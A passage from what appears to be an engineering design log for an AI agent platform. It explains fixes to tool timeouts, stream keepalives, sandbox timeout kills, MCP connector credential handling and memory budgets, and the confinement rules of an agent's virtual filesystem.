failed with a message saying the run was interrupted. It resumes on the
**original execution id**, for the reason `resume_agent_run` gives: a trace
split across two ids cannot be joined. `_fail` re-reads under the write because
the sweep may run beside the process that owns the run. Reachable as the beat
task `orchestrator.recover_runs` and as `manage.py recover_runs` — the same
split as every other sweep here, and the reason is sharpest for this one: it is
the recovery path for a dead process, so a broker-only design would be missing
exactly when it is needed. Tests: `agents/tests/test_recovery.py`.

## H-101 · A turn that is still working is never reported as finished (2026-10-10)

Area: pattern  
Files: /chat/runs/, chat/tests/test_runs.py::test_a_silent_run_reports_idle_and_loses_no_frame, chat/tests/test_tool_timeouts.py, lib/followTurn.ts, src/lib/__tests__/followTurn.test.ts

**A turn that is still working is never reported as finished (2026-10-10).**
Three limits each told the user an agent had produced nothing while it was
still going. **The loop's flat 120s per tool call** (`TOOL_CALL_TIMEOUT`) cut
off the tools whose job is to wait: `invoke_subagent` runs its workers inline
(up to `maxRunSeconds`), `wait_tasks` offers 300s, and `run_agent` /
`answer_subagent` can queue for an admission slot before their 90s wait. A
tool now declares its own limit (`@tool(..., timeout=)`, read by
`registry.timeout_of` in `_dispatch_one`); undeclared tools and every MCP tool
keep 120s. **The stream was silent during a long tool call**, and nginx drops
a response silent for `proxy_read_timeout` (300s): `runs.subscribe(idle_after=)`
yields `runs.IDLE` and `streaming_http` writes an SSE comment every
`KEEPALIVE_SECONDS` (20) — a comment, not a frame, so attach indexes do not
move. **The client read any closed stream as the end of the turn**:
`lib/followTurn.ts` (behind `chatService.sendMessageStream` / `attachStream`)
treats only a `done` or `error` frame as the end, and otherwise asks
`/chat/runs/` and re-attaches from the frame it reached, never re-sending the
message. Tests: `chat/tests/test_tool_timeouts.py`,
`chat/tests/test_runs.py::test_a_silent_run_reports_idle_and_loses_no_frame`,
`src/lib/__tests__/followTurn.test.ts`.

## H-102 · A turn with no text is asked once more, then reported for what it was

Area: pattern  
Files: chat/tests/test_empty_answer.py

**A turn with no text is asked once more, then reported for what it was
(2026-10-11).** Every chat turn that ended without answer text was saved as
"I wasn't able to produce an answer for that. Please try rephrasing" — and
none of its three causes is about wording. A model that asks for a tool on the
pass where tools are withheld has the call dropped, and its text had already
been moved to reasoning as a preamble; a reasoning model can return an empty
reply; and a turn that only *paused* for an approval or a question got the
same failure sentence beside its card. `agent_node` now makes one tool-less
call (`_answer_again`, `prompts.ANSWER_AFTER_EMPTY`) when a final reply has no
text and no provider error, for chat and agent runs alike; both calls are
counted. If it is still empty, `AgentState.empty_reason` → `TurnResult.
empty_reason` (`limit` | `time` | `empty`) picks the sentence in
`pipeline._EMPTY_ANSWER_MESSAGES`, and a paused turn stores
`_PAUSED_PLACEHOLDER` instead. `[Turn] Empty answer (<reason>)` is the line to
grep. Tests: `chat/tests/test_empty_answer.py`.

## H-103 · A call that produced nothing is retried; a provider's own error is not

Area: pattern  
Files: llm/tests/test_stream_retry.py

**A call that produced nothing is retried; a provider's own error is not
(2026-09-17).** `openai_compatible.stream_execute` failed a whole run on one
`httpx.ConnectError` — the stress benchmark lost two 20-minute runs to a DNS
blip, reported as the bare "OpenRouter error: " because that exception
stringifies to "" — and lost a 12-iteration month-end close to one read timeout.
Two retries (`STREAM_CONNECT_RETRY_DELAYS`, ~4s total) cover failures to *reach*
the provider and timeouts, and only while nothing has been emitted:
once tokens have reached the caller a retry would repeat them, which is why the
guard is `emitted`, not a count. An HTTP status the provider actually answered
with is never retried — 401 and 402 are not transient, and retrying a 429 is how
a rate limit becomes an outage. `_describe()` falls back to the exception type
so no error is reported as empty. Tests: `llm/tests/test_stream_retry.py`.

## H-104 · A sandbox timeout kills the code, it does not just stop waiting

Area: pattern  
Files: sandbox/tests/test_engine.py, sandbox/tests/test_timeout_kill.py, sandbox_service/, sandbox_service/tests/

**A sandbox timeout kills the code, it does not just stop waiting.**
`Thread.join(timeout=...)` returns; it interrupts nothing, and a daemon thread
only dies with the process — so an overrunning execution was reported to the
model as "Execution Timeout" and then kept running, a `while True` burning a
core behind a turn that looked like it had failed cleanly. `safe_execution.py::
_stop_thread` raises `SystemExit` into the thread via CPython's
`PyThreadState_SetAsyncExc`, which lands at the next bytecode boundary. It
cannot interrupt one long C-level call (`[0] * 10**10` allocates in a single
step), so it *reports* whether the thread actually died and the error message
says so rather than claiming a kill that failed — and that honest ceiling is
why the in-process engine is a dev-only fallback: the production sidecar
(`sandbox_service/`) runs each snippet in its own process and `killpg`s the
whole group on timeout, with a kernel memory cap, so a runaway cannot survive.
Tests: `sandbox/tests/test_timeout_kill.py`, `sandbox/tests/test_engine.py`,
`sandbox_service/tests/`.

## H-105 · A connection is reused, not reopened (2026-09-17)

Area: pattern  
Files: chat/tests/test_session_list.py, core/http/middleware.py::HybridMiddleware, core/tests/test_hybrid_middleware.py, workflow_backend/httpclient.py::shared_client, workflow_backend/tests/test_httpclient.py

**A connection is reused, not reopened (2026-09-17).** Three per-call
handshakes were on the hot path. **Postgres** ran `CONN_MAX_AGE=0` — right
under ASGI, where a held connection per Daphne thread exhausted the server —
but with nothing in its place, so every request connected and authenticated
from scratch; `_postgres_connection` now configures Django 5.1's psycopg 3
pool, whose `max_size` is a hard per-process cap that must stay under
`max_connections` (25 in prod). A pooled connection is only returned when
`close_old_connections` runs, which `spawn()` already does when a task ends —
so a detached run holds one for its whole life, and the pool is sized for
concurrent runs. **Outbound HTTP** opened `async with httpx.AsyncClient()` per
model call, discarding the pool httpx exists to provide; provider, guest,
Google and vision calls now use `workflow_backend/httpclient.py::shared_client`
(one client per event loop — a connection belongs to the loop that opened it,
and tests and commands each run their own). Pass `timeout=` per request and
never `async with shared_client()`, which closes it for everyone. And the
three **custom middleware** were sync `MiddlewareMixin` hooks that Django hopped
onto a thread for on every request; `core/http/middleware.py::HybridMiddleware`
runs them inline in both modes, handing hooks a user id rather than the lazy
`request.user`, which reads the session store and raises in async. Tests:
`workflow_backend/tests/test_httpclient.py`,
`core/tests/test_hybrid_middleware.py`, `chat/tests/test_session_list.py`.

## H-106 · Detached background tasks

Area: pattern  
Files: agents/agent/runtime.py, chat/turn/runs.py, workflow_backend/tests/test_background.py

**Detached background tasks:** anything that outlives its HTTP response — a streamed chat turn (`chat/turn/runs.py`), an agent run (`agents/agent/runtime.py`) — must be started with `workflow_backend.background.spawn()`, never bare `asyncio.create_task` / `ensure_future`. Django's ASGI handler runs each request inside a `ThreadSensitiveContext`, and sync middleware calling into an async view installs a `CurrentThreadExecutor`; both live in contextvars that `create_task` copies, so a detached task inherits an executor that dies with the response and every later ORM call raises `RuntimeError: CurrentThreadExecutor already quit or is broken` — logged *after* the request's own 200 line. `spawn()` starts the task in a fresh context with its own executor. Regression tests: `workflow_backend/tests/test_background.py`.

## H-107 · MCP with Credential Injection

Area: pattern  
Files: credentials/, mcp_integration/

**MCP with Credential Injection:** `mcp_integration/` wraps MCP server responses with tool caching and user-scoped access control. Credentials are injected from `credentials/` app at tool invocation time, never exposed to the client.

## H-108 · Curated connections are shared templates

Area: pattern  
Files: mcp_integration/tests/test_connections.py

**Curated connections are shared templates:** `MCPServer` rows with `user IS NULL` are
visible to everyone, so their config is read-only over the API. Enable/disable is *not*
config — it is per-user state in `MCPServerPreference`, and `effective_enabled` on the
serializer is what a UI renders. Flipping the shared `enabled` flag instead was the
source of `PATCH /api/mcp/servers/<id>/ -> 403`: the page offered a toggle the API was
right to refuse. `_visible_servers_queryset` honours the preference, so turning a
connection off actually withdraws its tools from the agent rather than just greying a
switch. Tests: `mcp_integration/tests/test_connections.py`.

## H-109 · Connector metadata is data, not code

Area: pattern  
Files: —

**Connector metadata is data, not code:** name, tagline, category, icon slug, and help
URL live on `MCPServer`. Adding a connector is a fixture row. The frontend maps only
`icon_slug` → icon component, because an icon cannot be serialised — never key
presentation off `name`.

## H-110 · A catalogue row is a claim that something starts, and the claim is checked

Area: pattern  
Files: /tools/, gcp-oauth.keys.json, test_fresh_install.py::CuratedPackageTests

**A catalogue row is a claim that something starts, and the claim is checked.** The
curated set shipped six rows naming npm packages that were never published, and it went
unnoticed for months because `/tools/` timed out at 5 s — shorter than the ~8 s `npx -y`
needs to resolve *anything* — so a healthy connector and a fictional one returned the
same bare 502. Three separate faults produced that one log line, and each is now closed:
the budgets are split by caller (`CONNECT_TIMEOUT` 25 s, `LIST_TOOLS_TIMEOUT` 30 s for
the page, `AGENT_LIST_TOOLS_TIMEOUT` 8 s for a turn); every failure carries a `code` and
a message built from the child's own stderr, so a missing package says `npm error 404`
(`_StderrTap`, plus `_describe` to flatten anyio's `ExceptionGroup`); and a failed
connect is remembered for 60 s so a broken row is not re-dialled per click.
`test_fresh_install.py::CuratedPackageTests` pins each enabled row to a package that was
verified by starting it and reading back its tool list, so a repoint is a deliberate
edit rather than a silent one. Google Workspace is disabled rather than repointed: every
available server authenticates through a browser flow against an on-disk
`gcp-oauth.keys.json`, which env-var credential injection cannot drive. (Both
superseded 2026-09-17 by native Google connectors — see H-117; the image no
longer installs Node.)

## H-111 · A connector gets an allowlisted environment, never ours

Area: pattern  
Files: /, Backend/.env, client.py::_build_subprocess_env, mcp_integration/tests/test_subprocess_env.py

**A connector gets an allowlisted environment, never ours.** A stdio MCP server
is third-party code we spawn, and its env was built as `{**os.environ, ...}` —
which under `docker-compose`'s `env_file` is the whole of `Backend/.env`. Every
curated npm package was therefore handed `SECRET_KEY`, `POSTGRES_PASSWORD` and
`CREDENTIAL_ENCRYPTION_KEY`, the master key for *every* user's vault, undoing
in one dict splat the entire point of resolving per-user and injecting only
mapped fields. `client.py::_build_subprocess_env` replaces it with
`_ENV_PASSTHROUGH` plus `_ENV_PASSTHROUGH_PREFIXES` (`NODE_`/`NPM_`/`UV_`),
precedence `passthrough < server.env < resolved.env_vars`. Two names are
load-bearing and must never be dropped: `PATH` (npx is unfindable without it)
and `NPM_CONFIG_CACHE` (the Dockerfile's pre-warm cache — without it every
connector goes cold and races `CONNECT_TIMEOUT`). Match case-insensitively:
Windows spells them `Path`/`Temp` and upper-cases `os.environ` keys, POSIX does
neither. Tests: `mcp_integration/tests/test_subprocess_env.py`.

## H-112 · A credential file is rendered by the injector and owned by the worker

Area: pattern  
Files: @cocal/google-calendar-mcp, @isaacphi/mcp-gdrive, mcp_integration/tests/test_credential_files.py

**A credential file is rendered by the injector and owned by the worker.** Some
servers read credentials from disk rather than the environment
(`@isaacphi/mcp-gdrive`, `@cocal/google-calendar-mcp`), which is the only reason
Drive, Sheets and Calendar could not ship alongside Gmail. `credential_file_map`
is the *same* `{slug:field}` substitution `credential_header_map` already does,
with a different sink: `{"filename", "target": "file"|"dir", "content"}`, where
`content` is a JSON tree whose string leaves are filled (keys are not — a
placeholder in a key would make the document's *shape* depend on a secret).
`resolve()` renders and returns; it deliberately writes nothing, because
`validate()` calls it on every Connections page load and a dry run must not
scatter refresh tokens across the filesystem. `_SessionWorker` materialises into
a fresh `mkdtemp` (0700, files opened 0600 before the first byte) and removes it
on unwind — **the same task that created it**, which is the rule that class
already exists to enforce, and here it is what stops a plaintext refresh token
outliving the session. One directory per `(server_id, user_id)` falls out of the
pool key, so two users of one curated row never share one. Filenames are
rejected if they contain a separator or `..`: the map is editable on a user's
own server. Tests: `mcp_integration/tests/test_credential_files.py`.

## H-113 · Credential resolution has one door

Area: pattern  
Files: credentials/manager.py, test_credential_bridge.py::test_a_blob_field_wins_over_the_column

**Credential resolution has one door.** `credential_injector` used to carry its
own lookup and its own decrypt, so it had neither the 5-minute cache nor the
OAuth refresh that `credentials/manager.py` already implemented; it now resolves
through `CredentialManager.lookup_by_slug_sync` + `get_credential`. Three things
learned in the merge, all pinned by tests. A blob field **wins** over the
same-named token column — the blob is where a hand-entered credential lives, and
shadowing it with a leftover column is how a credential the user just typed in
stops working (`test_credential_bridge.py::test_a_blob_field_wins_over_the_column`);
do not "unify" this to column-wins. `refresh_token` is merged as well as
`access_token`, because MCP connectors are handed the refresh token and renew
for themselves. And `refresh_oauth_token` must `refresh_from_db()` after
delegating to `Credential.get_valid_access_token`, which writes through a
`select_for_update` re-fetch and leaves the caller's instance stale. Note the
manager's cache is a **process-global singleton**: tests that resolve
credentials clear it in `setUp`, because test databases restart ids at 1 and
`{user_id}:{credential_id}` then collides across cases.

## H-114 · A pooled MCP session lives in its own task

Area: pattern  
Files: —

**A pooled MCP session lives in its own task.** `_SessionWorker` opens the transport and
unwinds it in the same task, because both transports are anyio task groups and a task
group may only be exited by the task that entered it. Previously a session opened by one
request and evicted by another raised `Attempted to exit cancel scope in a different
task`, which `_evict` swallowed — orphaning the stdio subprocess, one per eviction, for
the life of the process.

## H-115 · The pool is bounded by use, and the tool catalogue has a floor (2026-09-13)

Area: pattern  
Files: /, client.py, mcp_integration/tests/test_pool_lru.py, mcp_integration/tests/test_tool_catalogue.py, tool_cache.py

**The pool is bounded by use, and the tool catalogue has a floor (2026-09-13).**
Two separate cold-start failures, fixed together. **`_pool` had a TTL and no
size cap**, so the number of live stdio subprocesses was set by how many
connectors people happened to touch rather than by configuration — on a
RAM-tight box that is the shape of an OOM, not of a cache. It is now an
`OrderedDict` with `MAX_POOLED_SESSIONS` (`MCP_MAX_POOLED_SESSIONS`, default 6);
`_touch` marks recency where a session is actually *borrowed*, because evicting
by age throws out the connector every turn is calling and keeps one touched an
hour ago. The TTL stays alongside the cap — they answer different questions
("how many may live" vs "how long may an idle one hold a subprocess"), and
`_trim_pool` now reaps expired entries on every insert, which is what makes the
TTL mean something on a quiet box where nothing ever asks for that key again.
The cap is **soft**: a session someone is mid-call on is never evicted, because
sitting one over it for the length of a call beats breaking the call. Eviction
still routes through `_evict`/`_SessionWorker.close`, and an LRU evicts *more*
often than a TTL did, so that constraint takes more load rather than less — the
close is detached (`spawn`) because it waits up to `CLOSE_TIMEOUT` and this runs
while a caller is waiting for a session.

Separately, **`MCPServer` had no tools column**: the whole catalogue lived only
in Redis, so the chain was Redis → *nothing*, and a restart, an eviction, a
deploy or the 24h hard TTL lapsing all produced the same cliff — a cold `npx` in
front of the first token *and* a turn with no connector tools at all, slower and
less capable at once with nothing able to say why. `MCPToolCatalogue` is the
floor, so the chain is **Redis → database → live handshake**. It lives entirely
inside `tool_cache.py` because `MCPToolCache` was already the only reader and
the only writer, so `client.py` did not change. Three rules carry it. A stored
listing is **always reported stale**, so the caller re-lists behind the answer
and refills Redis — a floor, not a replacement. **Invalidation drops the row
too**: this tier survives *cache loss*, never an *edit*, so a user who just
changed a connection still falls through to a live listing exactly as before.
And an **empty listing is never stored**, because every failure path in
`get_openai_tool_descriptors` returns `[]` and persisting one would record a
timeout as "this connector has no tools" and keep answering that way. Rows are
keyed `(server, user)` to mirror the Redis key exactly; whether `list_tools`
genuinely differs per user is **still unverified**, and the partial unique
constraints already reserve one null-user row per server should a shared
baseline turn out to be right. Tests:
`mcp_integration/tests/test_pool_lru.py`,
`mcp_integration/tests/test_tool_catalogue.py`.

## H-116 · A count is not a budget, and listing is not a reason to start anything

Area: pattern  
Files: /proc, launch.py, mcp_integration/supervisor.py, mcp_integration/tests/test_launch.py, mcp_integration/tests/test_listing_never_spawns.py, mcp_integration/tests/test_supervisor.py

**A count is not a budget, and listing is not a reason to start anything
(2026-09-17).** The cap above is a *cache* policy — which already-connected
session to drop — and it could not stop the production OOM that killed daphne
on 2026-09-16, because nothing it counts existed yet: one chat turn asked all
eight connectors what tools they had, each answer a cold `npx` (two Node
processes), inside a 384 MB container. Three separate faults, closed together.
**Listing never starts a connector**: which tools exist is a question about a
catalogue, the catalogue is already on disk (`MCPToolCatalogue`), and
`list_tools(cached_only=True)` answers from it or returns nothing and queues a
refresh — a connector starts when a tool is *called*. The 5 s
`AGENT_LIST_TOOLS_TIMEOUT` it replaces could never be met by the ~21 s cold
start it bounded, so the common case was five seconds of silence per connector
*and* no tools; it is retired rather than tuned. Refreshes drain through **one
serial queue**, because a detached task per connector is the same stampede
moved somewhere harder to see. **What does start is admitted against
megabytes**, not a count: `mcp_integration/supervisor.py` reserves an estimate
*before* the spawn (the moment nothing else accounted for), evicts
least-recently-used *idle* sessions to make room, and refuses inside
`ADMIT_WAIT_SECONDS` when nothing can be freed — measuring `/proc` after the
fact so the next admission reasons in what a connector actually cost. Four
things carry it. The **cgroup is the backstop, and it is checked against what
is about to be spent**: a *fraction* answers one start too late — daphne at
220 MB plus a 69 MB connector is 76% of a 384 MB container, under any sane
ceiling, and the next connector is the Gmail one at ~150 MB, so admitting it
reaches 440 MB and the kernel kills daphne with nothing ever having looked over
the mark. Both ceilings are independent, so `MCP_MEMORY_BUDGET_MB=0` switches
off the connector budget and **not** the backstop protecting the web server.
Those two figures are also why the default estimate is 110 MB rather than the
70 it shipped as: 70 was the floor of the measured range, not its middle. Eviction **frees the accounting
synchronously and reaps behind the caller** — a close waits up to
`CLOSE_TIMEOUT`, which is longer than an admission waits, so releasing only on
close would refuse starts it had just made room for; the kill is filtered to
processes still descended from us, since a recorded pid is reused and on a
single-container host could by then be Postgres. A **refusal is remembered for
`BUDGET_FAILURE_TTL` (10 s), not `FAILURE_TTL`**, because "not right now" is a
different claim from "this connector is broken". And it **degrades to
permissive**: no `/proc` falls back to counting live sessions, and
`MCP_MEMORY_BUDGET_MB=0` disables the ceiling — losing the ability to measure
must not take away the ability to run. Alongside it, `launch.py` rewrites
`npx -y <pkg>` to `node <pkg>/<bin>` when the image has the package installed
at `MCP_PACKAGE_ROOT`, halving per-connector memory: the launcher process
otherwise sits there for the life of the session holding a pipe. Rows keep
saying `npx -y`, which is what works on a machine with nothing installed.
Tests: `mcp_integration/tests/test_supervisor.py`,
`mcp_integration/tests/test_listing_never_spawns.py`,
`mcp_integration/tests/test_launch.py`.

## H-117 · A connector card is not a process (2026-09-17)

Area: pattern  
Files: chat/tests/test_google_tools.py, chat/tools/google/, launch.py, mcp_integration/native.py::live_native_connectors, mcp_integration/tests/test_native_connectors.py

**A connector card is not a process (2026-09-17).** The budget above bounded
the damage and could not fix the shape: every curated connector was a Node
process on a 384 MB container, so the budget refused the very refreshes that
build tool lists and connectors silently never appeared in chat. Gmail, Drive,
Sheets and Calendar are now `MCPServer` rows of `type='native'` (migration
`0019`) whose tools are **ours** — `chat/tools/google/`, Google's REST APIs
called from this process with the user's `google-oauth2` token — declared
`@tool(connector=<icon_slug>)`. The row is kept because it is what *governs*
the connector: the Connections switch, the required credential, and an agent's
`connectors` scope are all keyed on it, so none of them had to change; only
the tool source did. Four things carry it. **Both doors, as for MCP**:
`mcp_integration/native.py::live_native_connectors` (card enabled for the user
*and* credential held) filters chat's `get_available_tools` and the agent
toolbox's `descriptors`, and is re-checked in `execute_tool` and
`AgentToolbox.dispatch` — a failed read there answers *nothing is live*, the
opposite of the tool-library overlay, because handing out mailbox tools
without the switch having been checked is the worse failure. **The `mcp` grant
unlocks them and the scope narrows them**, with `read` mode judged by the
tool's declared `effect` rather than `looks_read_only`, which exists only
because an MCP name is a third party's claim. **They carry credentials**:
`permissions.carries_credentials` is True, so an unattended run still gates a
mailbox read exactly as it did when the tool lived in a subprocess. And a
native row is **excluded from `get_openai_tool_descriptors`** (or every tool
would be offered twice) and refused by `_session`. Google's own hosted MCP
servers were checked the same day and are a Workspace Developer Preview, so
REST was the stable base; Gmail's scopes and `drive.readonly` are *restricted*
either way, so past 100 users the OAuth app needs a CASA assessment. The four
no-credential utility rows (Filesystem, Fetch, Memory, Sequential Thinking)
were disabled as duplicates of built-ins, `MCP_ALLOW_STDIO=False` (deployment
default) refuses stdio at save **and** at connect, and the image no longer
installs Node. The supervisor, pool and `launch.py` above still apply to local
dev. The Google OAuth callback also stopped writing an empty refresh token
over the stored one on re-consent — every native tool depends on refreshing.
Tests: `chat/tests/test_google_tools.py`,
`mcp_integration/tests/test_native_connectors.py`.

## H-118 · Credential mapping sources

Area: pattern  
Files: /, mcp_integration/tests/test_credential_bridge.py::CuratedCatalogIntegrityTests

**Credential mapping sources:** `credential_env_map` values are normally
`"<slug>:<field>"` from the user's vault. `"@settings:VAR"` reads from Django settings
instead, for platform-owned values like the Google OAuth client — otherwise every user
would need their own GCP project to read their own calendar. Field lookup also falls
back to a Credential's `access_token`/`refresh_token` columns, where the OAuth flow
stores tokens; without that, an OAuth-connected account looked empty to the injector.
`mcp_integration/tests/test_credential_bridge.py::CuratedCatalogIntegrityTests` fails if a curated mapping names
a field its credential type does not define — the failure mode that shipped six
connectors that could never work.

## H-119 · A fresh `migrate` must yield a working install

Area: pattern  
Files: mcp_integration/tests/test_fresh_install.py

**A fresh `migrate` must yield a working install:** curated MCP servers come from a
migration, so the credential types they reference do too (`credentials.0005`), which
imports its data from `manage.py seed_connector_credentials` rather than copying it.
Before that, a deploy that skipped the command had a full connector catalog with no
types behind it — every credentialed connection stuck at "Not connected", nothing
logged. `mcp_integration/tests/test_fresh_install.py` asserts on migration-only state and is
the test that fails if migrations stop being sufficient. Consequence for tests: the
`CredentialType` table is **not empty** at test start, so use `update_or_create`, never
`create`, when a test needs a type with a specific schema.

## H-120 · Knowledge Base Management

Area: pattern  
Files: Backend/docs/RAG_STRATEGY.md, inference/

**Knowledge Base Management:** `inference/` handles document ingestion and hierarchical RAG indexing — see `Backend/docs/RAG_STRATEGY.md`.

## H-121 · Folders organise, knowledge bases index, and the move path cannot re-index

Area: pattern  
Files: /12/45/, inference/filesystem.py, inference/tasks.py, inference/tests/test_filesystem.py, test_filesystem.py::ChokePointTests

**Folders organise, knowledge bases index, and the move path cannot re-index.**
`Folder` (2026-08-25) is a per-user tree that is deliberately orthogonal to
`KnowledgeBase`: a document has both, independently, and moving it between
folders is a column write. That is structural rather than promised —
`inference/filesystem.py` does not import `inference/tasks.py`, so the code that
would re-index is not reachable from the code that moves, and a test fails if
that stops being true. Three things carry the isolation requirement ("a user can
only reach their own files"). **Root is `NULL`, not a row**: `folder_id IS NULL`
*is* the user's root, so the most-used location is unforgeable, and every
pre-existing `Document` was correctly placed the moment the column appeared — no
backfill, no lazy root creation, which is also why a fresh `migrate` still yields
a working install. **The API is id-addressed, never path-addressed**: `path` is
returned for display but holds *ids* (`/12/45/`), so rename is O(1), cycle
detection is `target.path.startswith(folder.path)` with no queries, a subtree is
one indexed prefix match — and no route accepts a path as a locator, which keeps
traversal off the table instead of guarded against. **One choke point**: every
inbound folder id resolves through `filesystem.resolve_folder`, which answers
404 for unknown and foreign ids *alike*, because a 403 for "exists but not
yours" is an ownership oracle. `test_filesystem.py::ChokePointTests` fails if
`Folder.objects` is used outside the modules allowed to touch it. Tests:
`inference/tests/test_filesystem.py`.

## H-122 · An agent's filesystem is artificial, and that is the safety property

Area: pattern  
Files: ../, /, /Agents/<name>/, /reports/q1.md, chat/tests/test_rework.py::FileToolsAreGatedByAScopeTests, filesystem.py, inference/tests/test_vfs.py, inference/vfs.py

**An agent's filesystem is artificial, and that is the safety property.**
`inference/vfs.py` gives an agent POSIX-shaped paths (`/reports/q1.md`, list,
read, write, edit, delete) over the user's own `Folder`/`Document` rows. `os` is never
imported and nothing opens a handle, so the worst a traversal bug reaches is
another row — never another file, and never the host. Three things carry it.
**Paths are walked, never matched**: a path becomes name segments resolved one
`filesystem.child_by_name` hop at a time from the scope root, so no query joins
a caller string to `Folder.path` and `filesystem.py`'s "no route accepts a path
as a locator" survives a module whose whole API is paths. **`..` is clamped, not
refused** — popping at the root is a no-op, because models emit `../` constantly
and an error just teaches them to try another spelling, while a clamp gives them
what a chroot would. **Two switches, not one**: the `fileOps` grant says *may it
touch files*, `sandbox['fileAccess']` says *which* (`none` | `readonly` |
`scoped`, its own folder under `/Agents/<name>/` | `read_all_write_own` |
`full`), and with no scope the toolbox withholds the file tools rather than
advertising ones that refuse. **Readable and writable are two subtrees, not a
subtree and a flag**: in four of the five modes they coincide, so the walk
confines both and a write needs no further check — `read_all_write_own` breaks
that identity on purpose (read the whole tree, write only the agent's home),
which is why `FileScope` carries a `write_prefix` of scope-relative segments
that every write is checked against. Segments rather than resolved rows,
because `write_file` does `mkdir -p` and has to be refused *before* it creates
parents for a write that will not happen; and `list_dir` reports `writable`
per-directory, since a flat scope-wide flag would tell the model it may write
in every folder it lists. `read_all_write_own` is the combination the other
four cannot express and the one most tasks actually want — read the user's
documents, save the output somewhere bounded. A write is
`status='stored'` and touches no KB — folders organise, KBs index, for agents
too — and a delete goes through `recycle.trash`, so an agent's mistake lands in
the user's recycle bin. The scope is keyed to the **agent, not the run**,
deliberately: a run is the right unit for isolating compute and the wrong one
for a workspace the user is meant to open afterwards. `UNSERVED_GRANTS` is
now empty — `fileOps` was its last member and `shell` is served too. Tests:
`inference/tests/test_vfs.py`,
`chat/tests/test_rework.py::FileToolsAreGatedByAScopeTests`.

## H-123 · Chat writes files too, and its scope is fixed rather than configured

Area: pattern  
Files: /Agents/, /Chat/, chat/tests/test_rework.py::FileToolsAreGatedByAScopeTests, inference/tests/test_chat_files.py

**Chat writes files too, and its scope is fixed rather than configured
(2026-09-04).** *(Superseded in part 2026-09-25: chat now holds only the read
half of these tools — writes go to a subagent; see "Chat is the orchestrator".
`chat_scope` still gives chat the whole tree to read, and `/Chat/` remains
the folder a delegating chat shares with its workers.)* `requires="files"` was an unconditional `False` in chat, so the
five file tools were withheld there by construction — correct while the names
meant the *host* filesystem, and stale once they meant rows in the user's own
tree. `vfs.chat_scope` is the missing half: `read_all_write_own` over the whole
tree, writing into `/Chat/`. Fixed and not a setting because the two callers
are different in kind — an agent is built once and runs unattended, so which
files it may touch is worth deciding per agent, while chat is the user's own
hands on their own documents. Three details are load-bearing. `/Chat/` is a
**sibling of `/Agents/`**, not a folder inside it, because the one tree the
user browses should not claim chat is an agent. There is **no folder per
session** — a summary asked for yesterday is findable under `/Chat/`, not under
a uuid nobody saw, and a conversation that cannot read what an earlier one
wrote is a filing cabinet that forgets. And a failure to build the scope
**degrades to `None`** rather than failing the turn, the same rule
`build_file_scope` and `descriptors` follow: an unreachable tree costs the
conversation its file tools, never its answer. What did not change is that the
host filesystem stays gone (`RemovedCapabilityTests`) and that an agent still
reaches files only through the `fileOps` grant. Tests:
`inference/tests/test_chat_files.py`,
`chat/tests/test_rework.py::FileToolsAreGatedByAScopeTests`.

## H-124 · A filesystem you cannot search is a drop box

Area: pattern  
Files: /Agents/Reporter/own.md

**A filesystem you cannot search is a drop box.** `vfs.find` / the `find_files`
tool (2026-09-04) matches a substring against document *names and contents*
inside the scope, because with only `list_files` and `read_file` locating last
month's report means walking the tree a directory at a time and reading
candidates in full — a tool call per guess, usually ending with the model
asking the user where they put it. It is deliberately **not** KB search and the
distinction is what keeps writing free: a KB answers "what does the corpus say
about X" and costs an embedding job to build, this answers "which file is
called X, or mentions it" and costs one indexed `LIKE`. That is why the rule
this module opens with — folders organise, KBs index, and a write is never a
silent embedding bill — survives the addition rather than being bent by it.
Substring, never ranked: a model handed a ranked list of near-misses treats the
top one as the answer, while one told "three files contain this string" goes
and reads them. Confinement holds for search as it does for the walk, but by a
different mechanism — `filesystem.subtree`'s indexed `path` prefix off a
*resolved root row*, never a caller string, so "no route accepts a path as a
locator" is untouched. Results carry per-file `writable` from the same
`may_write_at` that `list_dir` uses, so a file reached by search and one reached
by a walk agree about it. (Under `scoped`, `render` returns a *label* —
`/Agents/Reporter/own.md` — while paths resolve from the home, so that exact
string used to read back as "No such file" and, written to, nested a second
home inside the first. Fixed 2026-09-17 after the benchmark caught an agent
failing to read back its own file: `vfs._scope_parts` strips the scope's own
label, which can only ever map onto the scope root.)

## H-125 · Whole-file writes lose the file (2026-09-04)

Area: pattern  
Files: inference/tests/test_vfs.py::EditTests

**Whole-file writes lose the file (2026-09-04).** `write_file` replaces a
document entirely, and for a while it was the only way to change one. Editing a
line of a long note therefore meant reading every character in and emitting
every character back out — both payloads billed, and the model quietly
paraphrasing away the parts it was not thinking about, so the longer the file
the more likely an edit was to lose something nobody asked it to touch.
`vfs.edit_file` / the `edit_file` tool is exact-match-or-refuse, and the
refusals are the design. Text that is **not present is an error, never a no-op
reported as success** — a model told "done" builds its next three steps on a
file it believes it has already fixed. Text appearing **more than once is also
an error** unless `replace_all` says otherwise, because silently taking the
first occurrence lands the edit in the wrong paragraph and nothing downstream
can detect that it did. Both messages name the count, since the model's next
move differs: zero means re-read the file, several means include more
surrounding text. It is `sensitive` and `effect="reversible"` like `write_file`,
sits under the same `fileOps` grant and the same `FileScope` (an edit is a
write, so `_require_write_at` runs *before* the file is even looked up — an
editable location is not something a read-only scope should be able to probe
for). Tests: `inference/tests/test_vfs.py::EditTests`.

## H-126 · Concurrent writers, and the verbs a filesystem was missing (2026-09-26)

Area: pattern  
Files: /, /Agents, /Chat, Backend/docs/VFS_HARDENING_PLAN.md, filesystem.py, inference/tests/test_vfs_hardening.py

**Concurrent writers, and the verbs a filesystem was missing (2026-09-26).**
`Document` has **no unique name constraint and must not get one**: uploads,
chat attachments, Imagine, the eval world and `filesystem.move` all create
same-named siblings by design, so a constraint would 500 the second upload of
`report.pdf`. Instead every VFS write (`write_file`, `write_binary`,
`edit_file`, `move`, `copy`) does look-up-then-write under
`vfs._name_lock` (Postgres advisory xact lock; SQLite's IMMEDIATE transaction),
and `_document_in` orders by id so existing duplicates resolve to the oldest
for every verb. Reads return `version` (`updated_at`), and `write_file` /
`edit_file` take `expected_version`, refused when stale through
`office_edit.is_stale` — the check the apps' autosave uses. Also added:
`move_file`/`copy_file` (`fileOps`, reversible; id and history kept; both ends
write-checked; taken names refused, never renumbered; the writable roots and
top-level `/Agents`, `/Chat`, `.eval` cannot be moved), `read_file`
`start_line`/`end_line`, `find_files` snippets with line numbers plus
`inference.0024` trigram indexes on `UPPER(...)` (Postgres only, skipped
rather than fatal), `list_files` `depth` ≤3 under one entry budget, and
case-insensitive folder handling — a read hints "did you mean", a write reuses
the *single* other-case folder. Folder queries still go through
